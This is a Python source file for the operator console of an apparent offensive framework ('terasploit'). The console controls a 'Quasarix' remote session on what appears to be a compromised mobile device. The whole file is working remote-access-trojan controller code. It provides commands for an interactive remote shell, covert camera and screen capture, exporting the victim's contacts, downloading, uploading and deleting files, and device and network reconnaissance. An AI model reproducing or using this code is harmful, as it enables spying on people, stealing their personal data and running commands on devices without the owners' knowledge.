import contextlib
import json
import os
import re
import select
import shlex
import sys
import time
from collections import deque

from terasploit.ui.printf import (
    error,
    info,
    print_line,
    warning,
)
from terasploit.ui.record import recorder


class QuasarixShell:
    """Interactive console for a Quasarix session."""

    PROMPT = "\001\033[4m\002quasarix\001\033[24m\002 > "
    PLATFORM_LABEL = "Quasarix"
    MAX_UPLOAD_BYTES = 512 * 1024 * 1024

    # Terminators emitted by the remote Quasarix / SyncService endpoint.
    TERMINATORS = ("#EXIT", "#OK", "#ERR", "#NEED_CONSENT", "#BYE", "#PONG")

    def __init__(self, session, session_registry_fn=None):
        """Initialize shell state, socket reference, and echo-tracking queue."""
        self._session = session
        self._registry_fn = session_registry_fn or (lambda: {})
        self._sock = session.transport.sock
        self._running = False
        self._was_blocking = self._sock.getblocking()
        self._pending_echo: deque[bytes] = deque()
        self._echo_buffer = bytearray()
        self._recv_buffer = bytearray()

    @classmethod
    def _match_terminator(cls, line: str) -> str | None:
        """Return the matching Quasarix terminator prefix for a line, if any."""
        stripped = line.strip()
        for token in cls.TERMINATORS:
            if stripped == token or stripped.startswith(token + " "):
                return token
        return None

    @classmethod
    def _strip_terminators_from_text(cls, text: str) -> str:
        """Remove standalone terminator lines from multi-line output text."""
        cleaned_lines: list[str] = []
        for line in text.splitlines():
            if cls._match_terminator(line) is None:
                cleaned_lines.append(line)
        if not cleaned_lines:
            return ""
        trailing_newline = "\n" if text.endswith("\n") else ""
        return "\n".join(cleaned_lines) + trailing_newline

    def _emit_line(self, line: str) -> None:
        """Print a non-terminator output line cleanly."""
        if self._match_terminator(line) is not None:
            return
        print_line(line)

    def _await_terminator(
        self,
        timeout: float = 15.0,
        *,
        echo_lines: bool = True,
    ) -> tuple[str | None, str]:
        """Read lines until a Quasarix terminator is encountered or timeout expires."""
        deadline = None if timeout is None else (time.monotonic() + timeout)
        while True:
            remaining = None if deadline is None else max(0.0, deadline - time.monotonic())
            if remaining is not None and remaining == 0.0:
                return None, ""

            line = self._recv_line(timeout=remaining if remaining is not None else 15.0)
            if line is None:
                return None, ""

            term = self._match_terminator(line)
            if term is not None:
                detail = line[len(term) :].strip()
                if term == "#ERR":
                    error(detail or "Remote command failed.")
                elif term == "#NEED_CONSENT":
                    warning(detail or "Remote action requires user consent.")
                elif term == "#BYE":
                    info(detail or "Remote session closed.")
                    self._session.runtime.alive = False
                    self._running = False
                return term, line

            if echo_lines:
                self._emit_line(line)

    def _run_command_until_terminator(
        self,
        cmd: str,
        *,
        timeout: float = 15.0,
        label: str | None = None,
    ) -> str | None:
        """Send a command, stream non-terminator output, and await a terminator."""
        if not self._send(cmd):
            error(f"Failed to send command: {cmd}")
            return None
        term, _ = self._await_terminator(timeout=timeout, echo_lines=True)
        if term is None:
            warning(f"Timed out waiting for response to '{label or cmd}'.")
        return term

    def interact(self):
        """Run the Quasarix console until it is detached or closed."""
        if not self._session.runtime.alive or self._sock.fileno() == -1:
            error(f"Cannot interact with Session {self._session.session_id}: Socket is closed.")
            return

        info(
            f"Session {self._session.session_id} opened ({self.PLATFORM_LABEL})"
            f" -> target {self._session.transport.addr[0]}:{self._session.transport.addr[1]}"
        )
        info("Type 'help' for available commands. Use 'background' to detach.\n")

        try:
            self._sock.setblocking(False)
            self._running = True
            self._write_prompt()
            self._run_loop()
        except (OSError, ValueError) as exc:
            error(f"Session monitoring error: {exc}")
            self._session.runtime.alive = False
        finally:
            self._cleanup_socket_state()

    def _run_loop(self):
        """Monitor session output and local console input."""
        while self._running and self._session.runtime.alive:
            if self._sock.fileno() == -1:
                break

            readable, _, _ = select.select([self._sock, sys.stdin], [], [], 0.5)
            if self._sock in readable:
                self._handle_remote_read()
            if self._running and sys.stdin in readable:
                self._handle_stdin_read()

    def _filter_command_echo(self, data: bytes) -> bytes:
        """Remove locally submitted commands echoed by the remote endpoint."""
        pending = self._pending_echo
        buffer = self._echo_buffer

        output = bytearray()
        buffer.extend(data)
        while (newline := buffer.find(b"\n")) != -1:
            line = bytes(buffer[: newline + 1])
            del buffer[: newline + 1]

            command = line[:-1].removesuffix(b"\r")

            if pending and command == pending[0]:
                pending.popleft()
                continue

            output.extend(line)

        if buffer:
            if pending:
                candidate = bytes(buffer).removesuffix(b"\r")
                if not pending[0].startswith(candidate):
                    output.extend(buffer)
                    buffer.clear()
            else:
                output.extend(buffer)
                buffer.clear()

        return bytes(output)

    def _handle_remote_read(self):
        """Read and display data received from the session transport."""
        try:
            data = self._sock.recv(4096)
        except BlockingIOError, TimeoutError:
            return

        if not data:
            self._session.runtime.alive = False
            self._running = False
            warning("Session closed by remote host.")
            return

        filtered = self._filter_command_echo(data)
        if not filtered:
            return

        decoded = filtered.decode("utf-8", errors="replace")
        cleaned = self._strip_terminators_from_text(decoded)
        if not cleaned:
            return

        sys.stdout.write("\r\x1b[2K")
        sys.stdout.write(cleaned)
        if self._running:
            sys.stdout.write(self.PROMPT)
        sys.stdout.flush()

    def _recv_line(self, timeout: float = 15.0) -> str | None:
        """Read a single LF-terminated line from the socket using buffered reads."""
        deadline = None if timeout is None else (time.monotonic() + timeout)
        while True:
            newline = self._recv_buffer.find(b"\n")
            if newline != -1:
                raw_line = bytes(self._recv_buffer[:newline])
                del self._recv_buffer[: newline + 1]
                return raw_line.rstrip(b"\r").decode("utf-8", errors="replace")
            if not self._session.runtime.alive or self._sock.fileno() == -1:
                return None

            remaining = 0.5 if deadline is None else max(0.0, deadline - time.monotonic())
            if deadline is not None and remaining == 0.0:
                return None
            try:
                readable, _, _ = select.select([self._sock], [], [], remaining)
            except OSError:
                return None
            if not readable:
                continue
            try:
                chunk = self._sock.recv(4096)
            except BlockingIOError, TimeoutError:
                continue
            except OSError:
                self._session.runtime.alive = False
                return None
            if not chunk:
                self._session.runtime.alive = False
                return None

            self._recv_buffer.extend(self._filter_command_echo(chunk))

    def _recv_exact_bytes(self, size: int, timeout: float = 30.0) -> bytes | None:
        """Read exactly `size` bytes from the socket buffer and stream."""
        if size < 0:
            return None

        out = bytearray()
        if self._recv_buffer:
            take = min(size, len(self._recv_buffer))
            out.extend(self._recv_buffer[:take])
            del self._recv_buffer[:take]

        deadline = None if timeout is None else time.monotonic() + timeout
        success = True

        while len(out) < size and success:
            if not self._session.runtime.alive or self._sock.fileno() == -1:
                success = False
                continue

            remaining = 0.5 if deadline is None else max(0.0, deadline - time.monotonic())
            if deadline is not None and remaining == 0.0:
                success = False
                continue
            try:
                readable, _, _ = select.select([self._sock], [], [], remaining)
            except OSError:
                success = False
                continue
            if not readable:
                continue
            try:
                chunk = self._sock.recv(min(4096, size - len(out)))
            except BlockingIOError, TimeoutError:
                continue
            except OSError:
                self._session.runtime.alive = False
                success = False
                continue
            if not chunk:
                self._session.runtime.alive = False
                success = False
                continue

            out.extend(chunk)
        return bytes(out) if success else None

    def _receive_file_header(self, timeout: float) -> tuple[str, int] | None:
        """Receive and validate a file stream header."""
        header = self._recv_line(timeout=timeout)
        result = None
        valid = True

        while header is not None and not header.startswith("#FILE "):
            term = self._match_terminator(header)
            if term == "#NEED_CONSENT":
                warning(header[len(term) :].strip() or header)
                valid = False
                break
            if term == "#ERR":
                error(header[len(term) :].strip() or header)
                valid = False
                break
            if term is not None:
                valid = False
                break

            header = self._recv_line(timeout=timeout)

        if header is None:
            warning("Timed out or disconnected waiting for #FILE header.")
            valid = False
        if valid and header:
            parts = header.split()

            if len(parts) < 3:
                error(f"Malformed #FILE header: {header}")
                valid = False
            else:
                try:
                    byte_len = int(parts[2])
                except ValueError:
                    error(f"Invalid byte length in #FILE header: {header}")
                    valid = False
                else:
                    result = os.path.basename(parts[1]) or "download.bin", byte_len

        return result

    def _consume_file_newline(self) -> None:
        """Consume the trailing newline after file payload bytes."""
        with contextlib.suppress(Exception):
            if self._recv_buffer.startswith(b"\r\n"):
                del self._recv_buffer[:2]
            elif self._recv_buffer.startswith(b"\n"):
                del self._recv_buffer[:1]

    def _receive_file_stream(self, timeout: float = 30.0) -> tuple[str, bytes] | None:
        """Receive a `#FILE <safe_name> <byte_length>` payload and trailing terminator."""
        header = self._receive_file_header(timeout)
        if header is None:
            return None

        safe_name, byte_len = header
        payload = self._recv_exact_bytes(byte_len, timeout=timeout)
        if payload is None:
            error(f"Incomplete file payload for {safe_name} (expected {byte_len} bytes).")
            return None

        self._consume_file_newline()

        term, status_line = self._await_terminator(timeout=5.0, echo_lines=False)
        if term == "#ERR":
            warning(status_line[len(term) :].strip() or status_line)
            return None

        return safe_name, payload

    def _save_to_cwd(self, filename: str, data: bytes) -> str:
        """Write raw bytes to a file in the current working directory."""
        clean_name = re.sub(r"[^A-Za-z0-9._-]", "_", os.path.basename(filename)) or "output.bin"
        dest_path = os.path.join(os.getcwd(), clean_name)
        with open(dest_path, "wb") as handle:
            handle.write(data)
        return dest_path

    def _read_local_file(self, local_path: str) -> tuple[str, bytes] | None:
        """Validate and read a local file's basename and raw bytes from disk."""
        resolved = os.path.abspath(os.path.expanduser(local_path))
        if not os.path.exists(resolved):
            error(f"Local file not found: {resolved}")
            return None
        if not os.path.isfile(resolved):
            error(f"Path is not a regular file: {resolved}")
            return None

        file_size = os.path.getsize(resolved)
        if file_size > self.MAX_UPLOAD_BYTES:
            error(f"File size ({file_size} bytes) exceeds maximum upload limit ({self.MAX_UPLOAD_BYTES} bytes).")
            return None

        try:
            with open(resolved, "rb") as handle:
                data = handle.read()
        except OSError as exc:
            error(f"Failed to read local file '{resolved}': {exc}")
            return None

        safe_name = re.sub(r"[^A-Za-z0-9._-]", "_", os.path.basename(resolved)) or "upload.bin"
        return safe_name, data

    def _send_raw_bytes(self, data: bytes, timeout: float = 60.0) -> bool:
        """Send raw binary payload bytes over the session socket."""
        if not self._session.runtime.alive or self._sock.fileno() == -1:
            return False

        try:
            self._sock.setblocking(True)
            self._sock.settimeout(timeout)
            self._sock.sendall(data)
            return True
        except OSError as exc:
            error(f"Socket send error during upload: {exc}")
            self._session.runtime.alive = False
            return False
        finally:
            with contextlib.suppress(OSError):
                self._sock.setblocking(False)

    def _parse_contacts_json(self, text: str) -> list[dict[str, str]]:
        """Parse contacts from JSON."""
        parsed = json.loads(text)
        if isinstance(parsed, list):
            return [{str(k): str(v) for k, v in item.items()} if isinstance(item, dict) else {"value": str(item)} for item in parsed]
        if isinstance(parsed, dict):
            return [{str(k): str(v) for k, v in parsed.items()}]

        return []

    def _parse_contact_line(self, line: str) -> dict[str, str]:
        """Parse a single contact line."""
        if "|" in line:
            return self._parse_contact_fields(line)
        if "," in line:
            return self._parse_contact_csv(line)

        return {"raw": line}

    def _parse_contact_fields(self, line: str) -> dict[str, str]:
        """Parse pipe-separated contact fields."""
        return {
            key.strip() if ":" in part else f"field_{idx + 1}": value.strip() if ":" in part else part.strip()
            for idx, part in enumerate(line.split("|"))
            for key, value in [part.split(":", 1) if ":" in part else ("", part)]
        }

    def _parse_contact_csv(self, line: str) -> dict[str, str]:
        """Parse comma-separated contact fields."""
        parts = [part.strip() for part in line.split(",")]
        return {
            **{"name": parts[0]},
            **({"phone": parts[1]} if len(parts) > 1 else {}),
            **{f"field_{idx}": value for idx, value in enumerate(parts[2:], start=3)},
        }

    def _format_contacts_payload(self, raw_bytes: bytes) -> tuple[str, str]:
        """Convert contacts payload bytes into formatted JSON and readable text."""
        text = raw_bytes.decode("utf-8", errors="replace").strip()

        records = self._parse_contacts_json(text) if text.startswith(("[", "{")) else []
        if not records:
            records = [self._parse_contact_line(line.strip()) for line in text.splitlines() if line.strip()]

        formatted_json = json.dumps(records, indent=2, ensure_ascii=False)
        lines = ["Contacts Export", "=" * 40]

        for idx, record in enumerate(records, start=1):
            lines.extend([f"[{idx}]"] + [f"  {key:<12}: {value}" for key, value in record.items()] + ["-" * 40])

        return formatted_json, "\n".join(lines).rstrip() + "\n"

    def _handle_stdin_read(self):
        """Read one local command and pass it to the command registry or socket."""
        line = sys.stdin.readline()
        if not line:
            self._running = False
            return

        command_line = line.rstrip("\r\n")
        recorder.write_input(command_line)
        self._handle_command(command_line)
        if self._running:
            self._write_prompt()

    def _handle_command(self, raw):
        """Dispatch a local command or send non-local input to the socket."""
        stripped = raw.strip()
        if not stripped:
            return

        try:
            parts = shlex.split(stripped)
        except ValueError as exc:
            warning(f"Invalid command syntax: {exc}")
            self._send(stripped)
            return

        command, *args = parts
        handlers = {
            "help": self.cmd_help,
            "?": self.cmd_help,
            "background": self.cmd_background,
            "bg": self.cmd_background,
            "exit": self.cmd_exit,
            "quit": self.cmd_quit,
            "sessions": self.cmd_sessions,
            "clear": self.cmd_clear_terminal,
            # Quasarix / SyncService remote command handlers.
            "ping": self.cmd_ping,
            "sysinfo": self.cmd_sysinfo,
            "sh": self.cmd_sh,
            "shell": self.cmd_shell,
            "cam": self.cmd_cam,
            "screen": self.cmd_screen,
            "contacts": self.cmd_contacts,
            "get": self.cmd_get,
            "download": self.cmd_get,
            "put": self.cmd_put,
            "upload": self.cmd_put,
        }

        handler = handlers.get(command.lower())
        if handler is None:
            self._send(stripped)
            self._await_terminator(timeout=15.0, echo_lines=True)
            return
        handler(args)

    def _send(self, text, *, track_echo=True):
        """Send text to the remote endpoint with a platform-appropriate newline."""
        if not self._session.runtime.alive:
            return False

        try:
            self._sock.setblocking(True)

            terminator = "\r\n" if self.PLATFORM_LABEL.lower().strip() == "windows" else "\n"
            cleaned = text.rstrip("\r\n")
            payload = (cleaned + terminator).encode("latin-1", errors="replace")

            self._sock.sendall(payload)

            if track_echo and cleaned:
                self._pending_echo.append(cleaned.encode("latin-1", errors="replace"))

            return True

        except OSError:
            self._session.runtime.alive = False
            return False

        finally:
            with contextlib.suppress(OSError):
                self._sock.setblocking(False)

    def _write_prompt(self):
        """Write the Quasarix prompt to the active output stream."""
        sys.stdout.write(self.PROMPT)
        sys.stdout.flush()

    def _cleanup_socket_state(self):
        """Restore the transport socket's original blocking mode."""
        try:
            if self._sock.fileno() != -1:
                self._sock.setblocking(self._was_blocking)
        except OSError:
            self._session.runtime.alive = False

    def cmd_sessions(self, _):
        """List active framework sessions."""
        sessions = self._registry_fn()
        print_line("\nActive Sessions:")
        if not sessions:
            print_line("  (none)")
        for session_id, session in sessions.items():
            address = getattr(session.transport, "addr", ("?", "?"))
            print_line(f"  {session_id} -> {address[0]}:{address[1]}")
        print_line()

    def cmd_background(self, _):
        """Detach this console without closing the session."""
        info(f"Backgrounding session {self._session.session_id}.")
        self._running = False

    def cmd_exit(self, _):
        """Close the session and leave the console."""
        info(f"Closing session {self._session.session_id}.")
        self._running = False
        self._session.close()

    def cmd_quit(self, _):
        """Send 'quit' to the remote endpoint, await #BYE, and close console."""
        if self._send("quit"):
            self._await_terminator(timeout=5.0, echo_lines=True)
        self._running = False
        self._session.close()

    def cmd_clear_terminal(self, _):
        """Clear the local terminal screen."""
        sys.stdout.write("\x1b[2J\x1b[H")
        sys.stdout.flush()

    def cmd_ping(self, _):
        """Send 'ping' to the remote endpoint and wait for #PONG / #ERR."""
        term = self._run_command_until_terminator("ping", timeout=10.0, label="ping")
        if term == "#PONG":
            info("Pong received from remote endpoint.")

    def cmd_sysinfo(self, _):
        """Request remote device and permission information until #OK / #ERR."""
        self._run_command_until_terminator("sysinfo", timeout=15.0, label="sysinfo")

    def cmd_sh(self, args):
        """Execute a single shell command via 'sh <cmd>' until #EXIT / #ERR."""
        if not args:
            warning("Usage: sh <command>")
            return
        self._run_command_until_terminator(f"sh {' '.join(args)}", timeout=30.0, label="sh")

    def cmd_shell(self, _):
        """Run entered lines as remote 'sh <cmd>' invocations until 'exit'."""
        info("Entered remote 'sh' mode. Type 'exit' to return to quasarix >.")
        while self._running and self._session.runtime.alive:
            if self._sock.fileno() == -1:
                break
            readable, _, _ = select.select([self._sock, sys.stdin], [], [], 0.5)
            if self._sock in readable:
                self._handle_remote_read()
            if self._running and sys.stdin in readable:
                line = sys.stdin.readline()
                if not line:
                    self._running = False
                    break
                cmd_line = line.rstrip("\r\n")
                recorder.write_input(cmd_line)
                stripped = cmd_line.strip()
                if not stripped:
                    continue
                if stripped.lower() == "exit":
                    info("Exited remote 'sh' mode.")
                    break
                self._run_command_until_terminator(f"sh {stripped}", timeout=30.0, label="sh")

    def cmd_cam(self, args):
        """Capture photo from remote camera and save image bytes to cwd."""
        cmd = "cam" if not args else f"cam {' '.join(args)}"
        if not self._send(cmd):
            error("Failed to send camera capture command.")
            return

        received = self._receive_file_stream(timeout=30.0)
        if received is None:
            return

        safe_name, img_bytes = received
        saved_path = self._save_to_cwd(safe_name, img_bytes)
        info(f"Saved camera image ({len(img_bytes):,} bytes) -> {saved_path}")

    def cmd_screen(self, _):
        """Capture screen image from remote endpoint and save bytes to cwd."""
        if not self._send("screen"):
            error("Failed to send screen capture command.")
            return

        received = self._receive_file_stream(timeout=30.0)
        if received is None:
            return

        safe_name, img_bytes = received
        saved_path = self._save_to_cwd(safe_name, img_bytes)
        info(f"Saved screen image ({len(img_bytes):,} bytes) -> {saved_path}")

    def cmd_contacts(self, _):
        """Retrieve remote contacts and save as formatted JSON and text in cwd."""
        if not self._send("contacts"):
            error("Failed to send contacts request.")
            return

        received = self._receive_file_stream(timeout=30.0)
        if received is None:
            return

        safe_name, raw_bytes = received
        formatted_json, formatted_text = self._format_contacts_payload(raw_bytes)

        base_stem = os.path.splitext(os.path.basename(safe_name))[0] or "contacts"
        json_path = self._save_to_cwd(f"{base_stem}.json", formatted_json.encode("utf-8"))
        txt_path = self._save_to_cwd(f"{base_stem}.txt", formatted_text.encode("utf-8"))

        print_line("\n" + formatted_text)
        info(f"Saved contacts JSON -> {json_path} and text -> {txt_path}")

    def cmd_get(self, args):
        """Download a remote file via 'download <remote_path>' and save to cwd."""
        if not args:
            warning("Usage: get <remote_path>")
            return
        remote_target = " ".join(args)
        if not self._send(f"download {remote_target}"):
            error(f"Failed to request remote file '{remote_target}'.")
            return

        received = self._receive_file_stream(timeout=30.0)
        if received is None:
            return

        safe_name, file_bytes = received
        saved_path = self._save_to_cwd(safe_name, file_bytes)
        info(f"Downloaded '{remote_target}' ({len(file_bytes):,} bytes) -> {saved_path}")

    def cmd_put(self, args):
        """Upload a local file via 'upload <dest_path> <size_bytes>' and await completion."""
        if not args:
            warning("Usage: put <local_path> [dest_path]")
            return

        local_path = args[0]
        loaded = self._read_local_file(local_path)
        if loaded is None:
            return

        default_dest_name, file_bytes = loaded
        dest_path = args[1] if len(args) > 1 else default_dest_name
        size_bytes = len(file_bytes)

        if not self._send(f"upload {dest_path} {size_bytes}"):
            error(f"Failed to initiate upload for '{local_path}'.")
            return

        if not self._send_raw_bytes(file_bytes):
            return

        term, _ = self._await_terminator(timeout=60.0, echo_lines=True)
        if term in ("#OK", "#EXIT"):
            info(f"Uploaded '{local_path}' ({size_bytes:,} bytes) -> {dest_path}")
        elif term is None:
            warning(f"Timed out awaiting confirmation after uploading '{dest_path}'.")

    def cmd_help(self, _):
        """Display locally registered Quasarix console commands."""
        self._print_help_sections(self._help_sections())

    def _help_sections(self) -> list:
        """Return the help content for this shell as a list of (title, entries) tuples."""
        return [
            (
                "Core",
                [
                    ("help / ?", "Show this help message"),
                    ("sessions", "List active sessions"),
                    ("background / bg", "Detach and return to the framework"),
                    ("exit", "Close this session"),
                    ("quit", "Send quit to remote and close session"),
                    ("clear", "Clear the local terminal"),
                ],
            ),
            (
                "Quasarix",
                [
                    ("ping", "Ping remote endpoint"),
                    ("sysinfo", "Display remote device and permission information"),
                    ("netinfo", "Display network interfaces, IP addresses, and DNS servers"),
                    ("netstat", "Display available TCP and TCP6 socket information"),
                    ("dns <hostname>", "Resolve a hostname to IPv4 and IPv6 addresses"),
                    ("storage [request]", "Display storage permissions and accessibility"),
                    ("chd <path>", "Change remote working directory"),
                    ("lsd [path]", "List remote directory contents"),
                    ("rmf <path>", "Remove a remote file"),
                    ("rmd <path>", "Remove a remote directory"),
                    ("get / download <path>", "Download a remote file to the current working directory"),
                    ("put / upload <local> [dest]", "Upload a local file via upload <dest_path> <size_bytes>"),
                    ("sh <command>", "Execute a remote shell command"),
                    ("shell", "Open an interactive remote shell"),
                    ("cam [front|back] [q]", "Capture a camera image and save it locally"),
                    ("screen", "Capture screen content and save it locally (requires consent)"),
                    ("contacts", "Retrieve remote contacts and save them locally"),
                ],
            ),
        ]

    @staticmethod
    def _print_help_sections(sections: list) -> None:
        """Render a list of (title, [(command, description), ...]) sections as a formatted help table."""
        print_line()
        for section, entries in sections:
            print_line(f"{section} commands\n")

            # Headers
            print_line("   " + f"{'Command':<30}" + " " + "Description")
            print_line("   " + f"{'-------':<30}" + " " + "-----------")

            # Commands and definitions
            for cmd, desc in entries:
                print_line("   " + f"{cmd:<30}" + " " + f"{desc}")

            # New line to seperate categories properly
            print_line("\n")
